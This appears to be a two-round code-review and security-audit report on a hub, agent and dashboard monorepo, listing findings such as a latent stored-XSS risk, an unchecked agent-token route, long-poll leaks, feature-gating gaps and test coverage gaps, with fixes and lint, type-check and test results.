- Disabled features (containers/github/jobs/scheduler) are gated in server.ts; /hooks/github is only registered with github feature. Agent still handles hub:container:create regardless of hub flags (daemon.ts:303), reachable only via hub.
- Agent->hub and hub->agent messages are Zod-parsed (agent-handler.ts:49, ws-client.ts:71, dashboard-handler.ts:33). @fastify/websocket attaches an error listener on sockets.

### Additional (dashboard / gates)
- MEDIUM D1 packages/dashboard/app/components/approval/AskUserQuestionDialog.vue:104: `v-html="promptText"` renders approval prompt_text unsanitized when options.previewFormat === 'html'. Stored XSS in the dashboard origin: script could call authenticated APIs (approve requests, POST /api/sessions => command execution on devbox). Currently the component is not imported by any other file (dead code), so latent. Fix: delete the html branch or sanitize with DOMPurify.
- LOW D2 pages/help/index.vue:208 v-html of renderMarkdown on static strings only (no user content); acceptable, verify renderMarkdown escapes.
- LOW D3 composables/useWebSocket.ts:88 console.log (lint warning; guarded by import.meta.dev).
- No package-boundary violations found (grep for cross-package imports empty).
- Not reviewed in depth (turn budget): xterm useTerminal disposal (useTerminal.ts/useReplay.ts contain dispose()), Pinia stores, approvals sdk/bulk routes, github/jobs/scheduler routes (disabled in prod), test quality (mocking of src/, timing).

### Gates (Node v24.22.3)
- pnpm -r type-check: PASS (shared, agent, hub, dashboard nuxt typecheck).
- pnpm lint: FAIL, 12 errors / 8 warnings, all no-unused-vars in tests and hub/src/costs/token-counter.ts:2 (normalizeModelId); agent parser.test.ts:1, shared approvals/templates/workforce tests.
- pnpm test (vitest): PASS, 58 files / 857 tests.

### Round 2 (xterm, stores, approvals sdk/bulk, gating, tests)

#### MEDIUM
- N1 packages/hub/src/routes/approvals.ts:420 + packages/agent/src/approvals/canusetool-bridge.ts:97-100: /api/approvals/sdk/request lives under /api so the cookie guard (auth.ts onRequest) applies, but the bridge authenticates only with `X-Agent-Token`, which this route never checks. In prod the bridge would get 401. The bridge is not imported by daemon.ts (only its own test), so the feature is dead/non-functional; the hub route is reachable by any dashboard-cookie holder. Fix: either wire it with a proper agent-token check (exempt route from cookie guard + verifyToken) or remove.
- N2 approvals.ts:545-561 sdk long-poll: busy-polls SQLite every 500ms for up to 600s per request, never stops when the client disconnects (the hook route does via reply.raw 'close' + waiter), so abandoned requests keep looping; nothing cancels it on app close (hook route uses waiter.cancelAll). Fix: use ApprovalWaiter and the close listener.
- N3 Test coverage gaps on critical paths: no tests for agent-handler.ts, dashboard-handler.ts, daemon.ts (658 lines, incl. handleSessionStart/handleBgStart root enforcement), ws-client reconnect/heartbeat (only URL resolution tested), dashboard (0 test files under packages/dashboard), PtySession input sanitization. The H1 close/reconnect race and H2 cwd bypass are therefore untested. Only hooks-config, attach-pool, agent-view and hub route tests (real SQLite + app.inject) cover the new devbox work.

#### LOW
- N4 approvals.ts bulk/respond: `approvalIds: z.array(z.string())` has no max length; bulk approve skips the risk/edit checks of single respond (accepted) and the DB transaction contains per-id audit appends (fine). Add `.max(200)`.
- N5 sdk/request returns `editedInput: response_text` even when the reviewer only typed a deny reason (responseText and editedInput share one column), so a deny reason can be consumed as edited tool input by a future SDK consumer. Approve path of the hook route also ignores editedInput entirely (stored, never sent as updatedInput): "edit" decision is a no-op for hooks.
- N6 useTerminal.ts:41-45: WebglAddon wrapped in try/catch but loadAddon failures at context-loss time are not handled (no `onContextLoss(() => addon.dispose())`); init() silently does nothing if containerRef is null at mount (no retry); theme hard-coded rather than design tokens. Teardown itself is correct: ResizeObserver disconnected, debounce cleared, terminal.dispose() in onUnmounted; useReplay disposes on unmount; sessions/[id].vue detaches on unmount.
- N7 Pinia stores (sessions/machines/approvals/queues/features): no intervals/subscriptions to clean (WS handled by composable, per rule); all check res.ok and expose error. But only the WS handler redirects to /login on 4401; a REST 401 after the 7-day cookie expires just surfaces "HTTP 401" in each store with no redirect.
- N8 Gating: github/jobs routes and /hooks/github only registered when features.github (jobs also needs github); scheduledTaskRoutes gated by features.scheduler; agentRoutes/orchestrator gated by features.containers. NOT gated: createEnforcementSweeper (server.ts, always started; timeout/cost kill, intended), queueRoutes, repoRoutes (repos table/poller routes live though github is off), costRoutes. The agent daemon still executes hub:container:create regardless of hub flags (defense in depth missing). /hooks/github signature check is correct (HMAC, length check + timingSafeEqual, 403 when no secret).
- N9 Tests quality: hub tests use real DB + inject (good); agent tests mock node-pty (third-party boundary, fine) and `../git-ops.js` in workspace-provisioner.test.ts (mocks a src module; isolates IO but hides real git behavior). Timing: approval-longpoll.test.ts uses real timers with a 10ms x100 poll (1s cap) and 5000ms wait windows; ~53 time-related usages across tests but only 5 files use fake timers, so remaining ones are wall-clock dependent and a flake risk on loaded CI.
